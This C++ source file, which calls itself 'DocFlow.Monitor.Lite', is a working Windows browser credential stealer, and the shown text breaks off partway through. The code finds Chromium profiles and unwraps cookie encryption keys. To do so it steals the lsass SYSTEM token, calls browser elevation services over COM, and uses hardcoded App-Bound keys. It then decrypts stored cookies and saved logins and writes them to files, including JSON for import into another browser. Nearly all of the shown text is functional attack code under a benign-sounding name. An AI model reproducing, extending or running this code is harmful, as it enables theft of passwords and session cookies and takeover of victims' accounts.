// ============================================================================
//  DocFlow.Monitor.Lite
//
//  Portable browser credential extractor for Windows.  For every supported
//  Chromium browser it locates the profile directories, reads `Local State`,
//  unwraps the cookie AES key (user DPAPI or App-Bound Encryption), reads the
//  profile's `Cookies` and `Login Data` SQLite databases, decrypts the blobs
//  with AES-256-GCM and serialises the plaintext into JSON / text documents.
//
//  App-Bound Encryption ("APPB" prefix) is unwrapped layer by layer: SYSTEM
//  DPAPI through a stolen lsass token, user DPAPI, an NCrypt-wrapped key, a
//  fixed XOR pad and the final AES-GCM step.  This needs an elevated process;
//  a non-elevated run falls back to the browser's elevation service.
//
//  Nothing is uploaded - every payload is written to disk instead:
//
//    output/lite/<BROWSER>/<profile>/Cookies            raw database copy
//    output/lite/browser-data/<X-Id>                    one file per payload
//    output/lite/browser-data/octo/<BROWSER>_<profile>.json  Octo import file
//
//  Build: build.bat (mingw64 g++, static, windowless).
// ============================================================================

#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <bcrypt.h>
#include <ncrypt.h>
#include <wincrypt.h>
#include <dpapi.h>
#include <tlhelp32.h>
#include <objbase.h>
#include <oleauto.h>

#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>

#include <algorithm>
#include <filesystem>
#include <string>
#include <vector>

namespace fs = std::filesystem;

static void dbgLine(std::vector<std::string>& dbg, const std::string& s);

// ============================================================================
//  Small helpers
// ============================================================================

using Bytes = std::vector<unsigned char>;

static void randomSeed() {
    srand(static_cast<unsigned>(GetTickCount64() ^ GetCurrentProcessId() ^ time(nullptr)));
    rand();
}

// Every X-Id is "<prefix>_7d4e91c2_<rand % 0xffffff : %06x>".
static std::string randomTag() {
    char buf[32];
    std::snprintf(buf, sizeof(buf), "7d4e91c2_%06x", rand() % 0xffffff);
    return buf;
}

static std::string hex32(uint32_t v) {
    char buf[16];
    std::snprintf(buf, sizeof(buf), "%08x", v);
    return buf;
}

static std::string hex64(uintptr_t v) {
    char buf[32];
    std::snprintf(buf, sizeof(buf), "%llx", (unsigned long long)v);
    return buf;
}

// "module.dll+0x1234" for an arbitrary address (crash diagnostics).
static std::string where(uintptr_t addr) {
    MEMORY_BASIC_INFORMATION mbi{};
    if (!VirtualQuery((LPCVOID)addr, &mbi, sizeof(mbi)) || !mbi.AllocationBase)
        return hex64(addr);
    wchar_t path[MAX_PATH]{};
    if (!GetModuleFileNameW((HMODULE)mbi.AllocationBase, path, MAX_PATH))
        return hex64(addr);
    fs::path p(path);
    std::string name = p.filename().string();
    return name + "+0x" + hex64(addr - (uintptr_t)mbi.AllocationBase);
}

// Everything lands in `<exe dir>\output\lite`.  An elevated launch can inherit
// an unrelated working directory (System32), so the executable's own location is
// the only stable anchor.
static fs::path g_outputRoot;

static fs::path exeDir() {
    wchar_t buf[MAX_PATH * 4]{};
    DWORD n = GetModuleFileNameW(nullptr, buf, (DWORD)(sizeof(buf) / sizeof(buf[0])));
    if (n == 0 || n >= sizeof(buf) / sizeof(buf[0])) return {};
    return fs::path(std::wstring(buf, n)).parent_path();
}

static fs::path resolveOutputRoot() {
    fs::path base = exeDir();
    if (!base.empty()) {
        std::error_code ec;
        fs::path out = base / "output" / "lite";
        fs::create_directories(out / "browser-data", ec);
        if (!ec) return out;
    }
    std::error_code ec;
    return fs::current_path(ec) / "output" / "lite";
}

static LONG WINAPI crashFilter(EXCEPTION_POINTERS* ep) {
    std::string text = "crash code=" + hex32(ep->ExceptionRecord->ExceptionCode) +
                       " at " + where((uintptr_t)ep->ExceptionRecord->ExceptionAddress) + "\r\n";
    for (DWORD i = 0; i < 12 && i < ep->ExceptionRecord->NumberParameters; ++i)
        text += " param" + std::to_string(i) + "=" +
                hex64((uintptr_t)ep->ExceptionRecord->ExceptionInformation[i]) + "\r\n";

    fs::path base = g_outputRoot.empty() ? fs::current_path() / "output" : g_outputRoot;
    HANDLE h = CreateFileW((base / "browser-data" / "crash.txt").c_str(), GENERIC_WRITE,
                           FILE_SHARE_READ, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL,
                           nullptr);
    if (h != INVALID_HANDLE_VALUE) {
        DWORD w = 0;
        WriteFile(h, text.data(), (DWORD)text.size(), &w, nullptr);
        CloseHandle(h);
    }
    return EXCEPTION_EXECUTE_HANDLER;
}

static void dbgLine(std::vector<std::string>& dbg, const std::string& s);
static void scanKeyCandidates(const Bytes& blob, std::vector<Bytes>& keys);

static std::string toUtf8(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string out((size_t)n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), out.data(), n, nullptr, nullptr);
    return out;
}

static std::string getEnv(const char* name) {
    const char* v = std::getenv(name);
    return v ? std::string(v) : std::string();
}

static bool pathExists(const fs::path& p) {
    std::error_code ec;
    return !ec && fs::exists(p, ec);
}

static bool isDirectory(const fs::path& p) {
    std::error_code ec;
    return !ec && fs::is_directory(p, ec);
}

static bool isRegularFile(const fs::path& p) {
    std::error_code ec;
    return !ec && fs::is_regular_file(p, ec);
}

// A running browser holds `Cookies` open with an exclusive share mode, so both
// reading and copying fail with ERROR_SHARING_VIOLATION until it lets go.  A few
// short retries ride out the moment it reopens the handle after a transaction.
static const int   kLockRetries     = 8;
static const DWORD kLockRetrySleep  = 40;   // ms, ~320 ms worst case

static bool readWholeFile(const fs::path& p, Bytes& out, DWORD* lastError = nullptr) {
    HANDLE h = INVALID_HANDLE_VALUE;
    DWORD err = 0;
    for (int attempt = 0; attempt < kLockRetries; ++attempt) {
        h = CreateFileW(p.c_str(), GENERIC_READ,
                        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                        nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE) break;
        err = GetLastError();
        if (err != ERROR_SHARING_VIOLATION) break;
        Sleep(kLockRetrySleep);
    }
    if (h == INVALID_HANDLE_VALUE) {
        if (lastError) *lastError = err;
        return false;
    }

    LARGE_INTEGER size{};
    if (!GetFileSizeEx(h, &size) || size.QuadPart < 0 || size.QuadPart > (LONGLONG)0x40000000) {
        CloseHandle(h);
        return false;
    }
    out.resize((size_t)size.QuadPart);
    DWORD done = 0;
    bool ok = out.empty() ||
              (ReadFile(h, out.data(), (DWORD)out.size(), &done, nullptr) && done == out.size());
    CloseHandle(h);
    if (!ok) out.clear();
    return ok;
}

static bool writeWholeFile(const fs::path& p, const void* data, size_t size) {
    std::error_code ec;
    fs::create_directories(p.parent_path(), ec);
    if (ec) return false;

    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;

    bool ok = (size == 0) ||
              (WriteFile(h, data, (DWORD)size, nullptr, nullptr) != 0);
    CloseHandle(h);
    return ok;
}

static bool writeWholeFile(const fs::path& p, const std::string& s) {
    return writeWholeFile(p, s.data(), s.size());
}

// Profile names lose their spaces before an X-Id is built and get '_' instead
// in the Login Data file id.  Windows-invalid characters are flattened the same
// way so the id stays a usable file name locally.
static std::string idSafe(std::string s, bool dropSpaces) {
    std::string out;
    out.reserve(s.size());
    for (char ch : s) {
        if (ch == ' ' && dropSpaces) continue;
        if (ch == ' ' || ch == '\\' || ch == '/' || ch == ':' ||
            ch == '*' || ch == '?' || ch == '"' || ch == '<' || ch == '>' || ch == '|')
            out.push_back('_');
        else
            out.push_back(ch);
    }
    return out;
}

static bool copyFileRaw(const fs::path& src, const fs::path& dst) {
    std::error_code ec;
    fs::create_directories(dst.parent_path(), ec);
    if (ec) return false;
    for (int attempt = 0; attempt < kLockRetries; ++attempt) {
        ec.clear();
        fs::copy_file(src, dst, fs::copy_options::overwrite_existing, ec);
        if (!ec) return true;
        Sleep(kLockRetrySleep);
    }
    return false;
}

// ============================================================================
//  Output sink:  writes every payload into output/browser-data
// ============================================================================

struct PayloadSink {
    fs::path root;                 // output/browser-data

    bool save(const std::string& id, const void* data, size_t size) {
        return writeWholeFile(root / id, data, size);
    }

    bool save(const std::string& id, const std::string& s) {
        return save(id, s.data(), s.size());
    }

    bool save(const std::string& id, const Bytes& b) {
        return save(id, b.data(), b.size());
    }
};

// ============================================================================
//  Base64 and JSON string extraction
// ============================================================================

static bool base64Decode(const std::string& in, Bytes& out) {
    static const int8_t table[256] = {
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,62,-1,-1,-1,63,
        52,53,54,55,56,57,58,59,60,61,-1,-1,-1,-1,-1,-1,
        -1, 0, 1, 2, 3, 4, 5, 6, 7, 8, 9,10,11,12,13,14,
        15,16,17,18,19,20,21,22,23,24,25,-1,-1,-1,-1,-1,
        -1,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,
        41,42,43,44,45,46,47,48,49,50,51,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1
    };

    out.clear();
    int val = 0, bits = -8;
    for (unsigned char c : in) {
        if (c == '=' ) break;
        int d = table[c];
        if (d < 0) continue;                 // whitespace / junk
        val = (val << 6) | d;
        bits += 6;
        if (bits >= 0) {
            out.push_back((unsigned char)((val >> bits) & 0xff));
            bits -= 8;
        }
    }
    return !out.empty();
}

// Finds  "key" : "value"  and returns the unescaped value.
static bool jsonStringValue(const std::string& json, const char* key, std::string& out) {
    std::string needle = "\"";
    needle += key;
    needle += "\"";

    size_t pos = json.find(needle);
    if (pos == std::string::npos) return false;
    pos += needle.size();

    auto skipWs = [&]() { while (pos < json.size() && (unsigned char)json[pos] <= ' ') ++pos; };
    skipWs();
    if (pos >= json.size() || json[pos] != ':') return false;
    ++pos;
    skipWs();
    if (pos >= json.size() || json[pos] != '"') return false;
    ++pos;

    out.clear();
    while (pos < json.size()) {
        char c = json[pos++];
        if (c == '\\' && pos < json.size()) {
            char esc = json[pos++];
            switch (esc) {
                case 'n': out.push_back('\n'); break;
                case 'r': out.push_back('\r'); break;
                case 't': out.push_back('\t'); break;
                default:  out.push_back(esc); break;
            }
        } else if (c == '"') {
            return true;
        } else {
            out.push_back(c);
        }
    }
    return true;
}

// ============================================================================
//  DPAPI
// ============================================================================

static bool dpapiUnprotect(const Bytes& in, Bytes& out) {
    out.clear();
    if (in.empty()) return false;

    DATA_BLOB din{};
    din.pbData = const_cast<BYTE*>(in.data());
    din.cbData = (DWORD)in.size();

    DATA_BLOB dout{};
    if (!CryptUnprotectData(&din, nullptr, nullptr, nullptr, nullptr, 0, &dout))
        return false;

    out.assign(dout.pbData, dout.pbData + dout.cbData);
    LocalFree(dout.pbData);
    return !out.empty();
}

// ============================================================================
//  AES-256-GCM
//
//  blob = "v10"/"v20" (3 bytes, optional) | nonce (12) | ciphertext | tag (16)
// ============================================================================

static bool aesGcmDecryptRaw(const Bytes& key, const unsigned char* nonce, size_t nonceLen,
                             const unsigned char* ct, size_t ctLen,
                             const unsigned char* tag, size_t tagLen, Bytes& out) {
    out.clear();
    if (key.empty() || !nonce || !tag) return false;

    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_KEY_HANDLE hkey = nullptr;
    bool ok = false;

    if (BCryptOpenAlgorithmProvider(&alg, L"AES", nullptr, 0) != 0) return false;

    if (BCryptSetProperty(alg, L"ChainingMode",
                          (PUCHAR)L"ChainingModeGCM", 0x20, 0) == 0) {
        // "KDBM", version 1, key length, key bytes
        BCRYPT_KEY_DATA_BLOB_HEADER hdr{};
        hdr.dwMagic = 0x4d42444b;            // 'KDBM'
        hdr.dwVersion = 1;
        hdr.cbKeyData = (ULONG)key.size();

        Bytes keyBlob(sizeof(hdr) + key.size());
        std::memcpy(keyBlob.data(), &hdr, sizeof(hdr));
        std::memcpy(keyBlob.data() + sizeof(hdr), key.data(), key.size());

        if (BCryptImportKey(alg, nullptr, L"KeyDataBlob", &hkey, nullptr, 0,
                            keyBlob.data(), (ULONG)keyBlob.size(), 0) == 0) {
            BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
            BCRYPT_INIT_AUTH_MODE_INFO(info);
            info.pbNonce = const_cast<PUCHAR>(nonce);
            info.cbNonce = (ULONG)nonceLen;
            info.pbTag   = const_cast<PUCHAR>(tag);
            info.cbTag   = (ULONG)tagLen;

            out.resize(ctLen);
            ULONG written = 0;
            NTSTATUS st = BCryptDecrypt(hkey, const_cast<PUCHAR>(ct), (ULONG)ctLen,
                                        &info, nullptr, 0, out.data(), (ULONG)ctLen,
                                        &written, 0);
            ok = (st == 0 && written == ctLen);
            if (!ok) out.clear();

            BCryptDestroyKey(hkey);
        }
    }
    BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static bool aesGcmDecrypt(const Bytes& key, const Bytes& blob, Bytes& out) {
    out.clear();

    size_t prefix = (blob.size() > 15 && blob[0] == 'v') ? 3 : 0;
    if (blob.size() < prefix + 28) return false;

    size_t ctLen = blob.size() - prefix - 12 - 16;
    return aesGcmDecryptRaw(key, blob.data() + prefix, 12,
                            blob.data() + prefix + 12, ctLen,
                            blob.data() + prefix + 12 + ctLen, 16, out);
}


// ============================================================================
//  App-Bound key unwrap (Chrome "APPB" blob)
//
//  Layout as written by the elevation service:
//     "APPB" | SYSTEM DPAPI blob | user DPAPI blob |
//     <flag> [encrypted AES key] <nonce> <ciphertext> <tag>
//  The first DPAPI layer only unwraps while impersonating SYSTEM; the second
//  one in the caller's own context.  The same data is reachable by asking the
//  browser's elevation service over COM (see above) - doing the layers locally
//  additionally survives when that service is unavailable.
// ============================================================================

static Bytes hexToBytes(const std::string& hex) {
    Bytes out;
    out.reserve(hex.size() / 2);
    for (size_t i = 0; i + 1 < hex.size(); i += 2)
        out.push_back((unsigned char)std::strtoul(hex.substr(i, 2).c_str(), nullptr, 16));
    return out;
}

static uint32_t readU32(const Bytes& b, size_t& pos) {
    uint32_t v = 0;
    if (pos + 4 <= b.size()) {
        std::memcpy(&v, b.data() + pos, 4);
        pos += 4;
    }
    return v;
}

// lsass.exe runs as SYSTEM, so its token can unwrap the SYSTEM DPAPI layer.
static bool impersonateSystem(bool& active) {
    active = false;

    DWORD pid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe{};
        pe.dwSize = sizeof(pe);
        if (Process32FirstW(snap, &pe)) {
            do {
                if (!_wcsicmp(pe.szExeFile, L"lsass.exe")) { pid = pe.th32ProcessID; break; }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
    }
    if (!pid) return false;

    HANDLE proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!proc) proc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!proc) return false;

    HANDLE token = nullptr;
    bool ok = OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY, &token) != 0;
    CloseHandle(proc);
    if (!ok) return false;

    HANDLE dup = nullptr;
    ok = DuplicateTokenEx(token, TOKEN_IMPERSONATE | TOKEN_QUERY, nullptr,
                          SecurityImpersonation, TokenImpersonation, &dup) != 0;
    CloseHandle(token);
    if (!ok) return false;

    HANDLE thread = GetCurrentThread();
    ok = SetThreadToken(&thread, dup) != 0;
    CloseHandle(dup);
    if (!ok) return false;

    active = true;
    return true;
}

static void revertSystem(bool active) {
    if (active) {
        HANDLE thread = GetCurrentThread();
        SetThreadToken(&thread, nullptr);
    }
}

// NCryptDecrypt against a key held by the elevation service's key container.
static bool cngDecrypt(const Bytes& in, const wchar_t* keyName, Bytes& out,
                       std::vector<std::string>& dbg) {
    out.clear();
    if (in.empty()) return false;

    NCRYPT_PROV_HANDLE prov = 0;
    LONG st = NCryptOpenStorageProvider(&prov, L"Microsoft Software Key Storage Provider", 0);
    if (st != 0) {
        dbgLine(dbg, "  abe:cng-open-prov:" + hex32((uint32_t)st));
        return false;
    }

    NCRYPT_KEY_HANDLE key = 0;
    st = NCryptOpenKey(prov, &key, keyName, 0, 0);
    if (st != 0) {
        dbgLine(dbg, "  abe:cng-open-key:" + hex32((uint32_t)st));
        NCryptFreeObject(prov);
        return false;
    }

    DWORD need = 0;
    st = NCryptDecrypt(key, const_cast<BYTE*>(in.data()), (DWORD)in.size(), nullptr,
                       nullptr, 0, &need, NCRYPT_SILENT_FLAG);
    bool ok = st == 0 && need != 0;
    if (!ok) dbgLine(dbg, "  abe:cng-size:" + hex32((uint32_t)st));
    if (ok) {
        out.resize(need);
        st = NCryptDecrypt(key, const_cast<BYTE*>(in.data()), (DWORD)in.size(), nullptr,
                           out.data(), need, &need, NCRYPT_SILENT_FLAG);
        if (st == 0) out.resize(need);
        else { dbgLine(dbg, "  abe:cng-dec:" + hex32((uint32_t)st)); out.clear(); ok = false; }
    }

    NCryptFreeObject(key);
    NCryptFreeObject(prov);
    return ok;
}

// Parses a decrypted key blob into 32-byte AES key candidates.
// Layout: u32 header_len | header | u32 content_len | flag + payload.
// Flags 1/2 select a static key, 3/4 an NCrypt-wrapped key plus a fixed pad;
// unknown flags (Edge) carry the key straight in the payload.
static bool parseAppBoundPayload(const Bytes& blob, std::vector<Bytes>& keys,
                                 std::vector<std::string>& dbg) {
    size_t pos = 0;
    if (blob.size() < 9) return false;

    {
        std::string head;
        char b[4];
        for (size_t i = 0; i < blob.size() && i < 60; ++i) {
            std::snprintf(b, sizeof(b), "%02x", blob[i]);
            head += b;
        }
        dbgLine(dbg, "  abe:blob=" + head);
    }

    uint32_t headerLen = readU32(blob, pos);
    if (pos + headerLen > blob.size()) return false;
    pos += headerLen;
    uint32_t contentLen = readU32(blob, pos);
    if (pos >= blob.size() || pos + contentLen > blob.size()) return false;

    const size_t contentStart = pos;
    unsigned char flag = blob[pos++];
    dbgLine(dbg, "  abe:flag=" + std::to_string((int)flag) +
                 " payload=" + std::to_string(contentLen));

    Bytes enc, nonce, ct, tag;
    Bytes aesKey;

    if (flag == 1 || flag == 2) {
        if (pos + 60 > blob.size()) return false;
        nonce.assign(blob.begin() + pos, blob.begin() + pos + 12); pos += 12;
        ct.assign(blob.begin() + pos, blob.begin() + pos + 32);    pos += 32;
        tag.assign(blob.begin() + pos, blob.begin() + pos + 16);

        // flag 1 = AES-GCM, flag 2 = ChaCha20-Poly1305 (not reproduced here).
        if (flag == 1)
            aesKey = hexToBytes("B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787");
        else
            return false;
    } else if (flag == 3 || flag == 4) {
        if (pos + 92 > blob.size()) return false;
        enc.assign(blob.begin() + pos, blob.begin() + pos + 32);   pos += 32;
        nonce.assign(blob.begin() + pos, blob.begin() + pos + 12); pos += 12;
        ct.assign(blob.begin() + pos, blob.begin() + pos + 32);    pos += 32;
        tag.assign(blob.begin() + pos, blob.begin() + pos + 16);

        const wchar_t* keyName = (flag == 3) ? L"Google Chromekey1"
                                             : L"Google Chromekey2";
        Bytes wrapped;
        bool cngActive = false;
        if (!impersonateSystem(cngActive)) {
            dbgLine(dbg, "  abe:cng-no-token");
            return false;
        }
        bool cngOk = cngDecrypt(enc, keyName, wrapped, dbg);
        revertSystem(cngActive);
        if (!cngOk || wrapped.size() != 32) {
            dbgLine(dbg, "  abe:cng-fail");
            return false;
        }

        Bytes pad = hexToBytes(flag == 3
            ? "CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390"
            : "208A6DA7114A44E6B463114BD9DA397E939ADEFEDBF4588117926B0F2C503158");
        aesKey.resize(32);
        for (size_t i = 0; i < 32; ++i) aesKey[i] = wrapped[i] ^ pad[i];
    } else {
        dbgLine(dbg, "  abe:unknown-flag");
        size_t end = contentStart + contentLen;
        if (end > blob.size()) end = blob.size();
        for (size_t off = contentStart; off + 32 <= end; ++off)
            keys.emplace_back(blob.begin() + off, blob.begin() + off + 32);
        return !keys.empty();
    }

    Bytes master;
    if (!aesGcmDecryptRaw(aesKey, nonce.data(), nonce.size(), ct.data(), ct.size(),
                          tag.data(), tag.size(), master) || master.size() != 32) {
        dbgLine(dbg, "  abe:unwrap-fail");
        return false;
    }

    if (std::find_if(keys.begin(), keys.end(),
                     [&](const Bytes& k) { return k == master; }) == keys.end())
        keys.push_back(master);

    dbgLine(dbg, "  abe:key-ok");
    return true;
}

// Unwraps "APPB" + DPAPI blobs down to the 32-byte v20 master key.
static bool unwrapAppBoundKey(const Bytes& abe, std::vector<Bytes>& keys,
                              std::vector<std::string>& dbg) {
    if (abe.size() < 8 || std::memcmp(abe.data(), "APPB", 4) != 0) {
        dbgLine(dbg, "  abe:bad-header");
        return false;
    }

    Bytes systemPlain;
    bool active = false;
    if (!impersonateSystem(active)) {
        dbgLine(dbg, "  abe:no-system-token");
        return false;
    }
    bool sysOk = dpapiUnprotect(Bytes(abe.begin() + 4, abe.end()), systemPlain);
    revertSystem(active);
    if (!sysOk) {
        dbgLine(dbg, "  abe:sys-dpapi-fail");
        return false;
    }
    dbgLine(dbg, "  abe:sys-dpapi:" + std::to_string(systemPlain.size()));

    Bytes blob;
    if (!dpapiUnprotect(systemPlain, blob)) {
        dbgLine(dbg, "  abe:user-dpapi-fail");
        return false;
    }

    return parseAppBoundPayload(blob, keys, dbg);
}


// ============================================================================
//  "Looks like text" heuristic
// ============================================================================

static bool looksText(const unsigned char* p, size_t n) {
    if (n == 0) return false;

    int w = MultiByteToWideChar(CP_UTF8, 0, (LPCCH)p, (int)n, nullptr, 0);
    if (w <= 0) return false;

    std::wstring wide((size_t)w, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, (LPCCH)p, (int)n, wide.data(), w);

    int back = WideCharToMultiByte(CP_UTF8, 0, wide.c_str(), w, nullptr, 0, nullptr, nullptr);
    if (back <= 0 || (size_t)back != n) return false;

    size_t ctrl = 0;
    for (wchar_t c : wide)
        if (c < 0x20 && c != L'\r') ++ctrl;

    return ctrl * 50 <= n;                    // <= 2 % control characters
}

static void trimTrailingNul(std::string& s) {
    while (!s.empty() && s.back() == '\0') s.pop_back();
}

// ============================================================================
//  App-Bound key acquisition
//
//  Route C: unwrap all four layers locally (see unwrapAppBoundKey above).
//           Needs an elevated process so lsass' SYSTEM token can be stolen.
//  Route A: direct CryptUnprotectData (works only when ABE is not enforced).
//  Route B: ask the browser's own elevation COM service to decrypt the blob.
//           The service only hands out the key if the caller passes its path
//           validation, so this is the fallback for a non-elevated run.
// ============================================================================

struct Guid {
    uint32_t d1;
    uint16_t d2;
    uint16_t d3;
    unsigned char d4[8];
};

// GUIDs of the Chrome / Brave / Opera elevation service and its two elevator
// interfaces.
static const Guid kChromeClsid = {0x708860E0, 0xF641, 0x4611, {0x88,0x95,0x7D,0x86,0x7D,0xD3,0x67,0x5B}};
static const Guid kChromeIid2  = {0x1BF5208B, 0x295F, 0x4992, {0xB5,0xF4,0x3A,0x9B,0xB6,0x49,0x48,0x38}}; // slot 5
static const Guid kChromeIid1  = {0xA949CB4E, 0xC4F9, 0x44C4, {0xB2,0x13,0x6B,0xF8,0xAA,0x9A,0xC6,0x9C}}; // slot 0

// Edge service and its three interfaces.
static const Guid kEdgeClsid = {0x1FCBE96C, 0x1697, 0x43AF, {0x91,0x40,0x28,0x97,0xC7,0xC6,0x97,0x67}};
static const Guid kEdgeIid1  = {0x12B23868, 0x6DCD, 0x4D1A, {0xAD,0x4C,0x65,0xB0,0x28,0x52,0x01,0xFC}}; // slot 8
static const Guid kEdgeIid2  = {0x05EB264E, 0x4D60, 0x4F34, {0xAD,0xB7,0x1F,0x98,0x3E,0x93,0x0A,0x79}}; // slot 5
static const Guid kEdgeIid3  = {0x8F7B6792, 0x784D, 0x4047, {0x84,0x5D,0x17,0x82,0xEF,0xBE,0xF2,0x05}}; // slot 2

// DecryptData signature: (this, [in] BSTR ciphertext,
// [out] BSTR* plaintext, [out] DWORD* last_error).  Passing the trailing
// DWORD* is mandatory - the proxy writes it unconditionally.
using DecryptSlot = HRESULT (__stdcall*)(void*, BSTR, BSTR*, DWORD*);

static bool callElevator(const Guid& clsid, const Guid& iid, int slot,
                         const Bytes& blob, Bytes& key,
                         std::vector<std::string>& dbg) {
    key.clear();

    IUnknown* obj = nullptr;
    HRESULT hrCreate = CoCreateInstance(*reinterpret_cast<const CLSID*>(&clsid), nullptr,
                                        CLSCTX_LOCAL_SERVER, *reinterpret_cast<const IID*>(&iid),
                                        reinterpret_cast<void**>(&obj));
    dbgLine(dbg, "  elev create hr=" + hex32((uint32_t)hrCreate) +
                 " obj=" + std::to_string((uintptr_t)obj));
    if (FAILED(hrCreate) || !obj)
        return false;

    CoSetProxyBlanket(obj, 10, 0xffffffff, nullptr, 6, 3, nullptr, 0x40);
    dbgLine(dbg, "  elev blanket-done");

    void** vtbl = *reinterpret_cast<void***>(obj);
    auto fn = reinterpret_cast<DecryptSlot>(vtbl[slot]);
    dbgLine(dbg, "  elev vtbl=" + hex32((uint32_t)(uintptr_t)vtbl) +
                 " slot=" + std::to_string(slot) +
                 " fn=" + hex32((uint32_t)(uintptr_t)fn));
    if (!fn) { obj->Release(); return false; }

    // The blob is tried without the "APPB" magic first, then with it.
    // The service expects the trimmed DPAPI blob (offset 4); offset 0 is kept
    // as a fallback for builds that strip the prefix on their own.
    static const size_t kOffsets[2] = {4, 0};
    bool ok = false;

    for (size_t vi = 0; vi < 2 && !ok; ++vi) {
        size_t off = kOffsets[vi];
        if (blob.size() <= off) continue;

        BSTR result = nullptr;
        DWORD lastError = 0;
        BSTR input = SysAllocStringByteLen(reinterpret_cast<const char*>(blob.data() + off),
                                           (UINT)(blob.size() - off));
        dbgLine(dbg, "  elev input=" + std::to_string((uintptr_t)input) +
                     " len=" + std::to_string(blob.size() - off));
        HRESULT hr = fn(obj, input, &result, &lastError);
        dbgLine(dbg, "  elev call off=" + std::to_string(off) +
                     " hr=" + hex32((uint32_t)hr) +
                     " last=" + hex32(lastError) +
                     " res=" + std::to_string((uintptr_t)result));
        if (input) SysFreeString(input);

        if (SUCCEEDED(hr) && result) {
            UINT n = SysStringByteLen(result);
            if (n >= 32) {
                key.assign(reinterpret_cast<unsigned char*>(result),
                           reinterpret_cast<unsigned char*>(result) + n);
                ok = true;
            }
        }
        if (result) SysFreeString(result);
    }

    obj->Release();
    dbgLine(dbg, "  elev release-done");
    return ok;
}

static bool elevatorDecrypt(const std::string& browser, const Bytes& abe,
                            std::vector<Bytes>& keys, std::vector<std::string>& dbg) {
    const bool edge = (browser == "EDGE");
    const Guid& clsid = edge ? kEdgeClsid : kChromeClsid;

    struct { const Guid* iid; int slot; } order[4]{};
    int count = 0;
    if (edge) {
        order[count++] = {&kEdgeIid1, 8};
        order[count++] = {&kEdgeIid2, 5};
        order[count++] = {&kEdgeIid3, 2};
    } else {
        order[count++] = {&kChromeIid2, 5};
        order[count++] = {&kChromeIid1, 5};
    }

    HRESULT init = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    bool uninit = SUCCEEDED(init);
    dbgLine(dbg, "  elev init hr=" + hex32((uint32_t)init));

    bool ok = false;
    for (int i = 0; i < count && !ok; ++i) {
        if (!order[i].iid) continue;
        Bytes plain;
        if (!callElevator(clsid, *order[i].iid, order[i].slot, abe, plain, dbg))
            continue;
        ok = parseAppBoundPayload(plain, keys, dbg);
        if (!ok) {
            scanKeyCandidates(plain, keys);
            ok = !keys.empty();
        }
    }

    if (uninit) CoUninitialize();
    return ok;
}

// Turns a decrypted App-Bound blob into 32-byte key candidates.
// TLV (u32 length prefix) first, then every 32-byte sliding window.
static void scanKeyCandidates(const Bytes& blob, std::vector<Bytes>& keys) {
    size_t pos = 0;
    bool tlvValid = true;

    while (pos + 4 <= blob.size()) {
        uint32_t n = (uint32_t)blob[pos] | ((uint32_t)blob[pos + 1] << 8) |
                     ((uint32_t)blob[pos + 2] << 16) | ((uint32_t)blob[pos + 3] << 24);
        if (n == 0 || pos + 4 + n > blob.size()) {
            tlvValid = false;
            break;
        }
        if (n == 32)
            keys.emplace_back(blob.begin() + pos + 4, blob.begin() + pos + 36);
        pos += 4 + n;
    }

    if (!tlvValid) {
        for (size_t off = 0; off + 32 <= blob.size(); ++off)
            keys.emplace_back(blob.begin() + off, blob.begin() + off + 32);
    }
}

struct KeyStore {
    Bytes v10;                       // classic DPAPI key
    std::vector<Bytes> k20;          // App-Bound candidates
};

// ============================================================================
//  Minimal winsqlite3 binding (system DLL, no extra library needed)
// ============================================================================

struct sqlite3;
struct sqlite3_stmt;

static constexpr int SQLITE_OK         = 0;
static constexpr int SQLITE_ROW        = 100;
static constexpr int SQLITE_DONE       = 101;
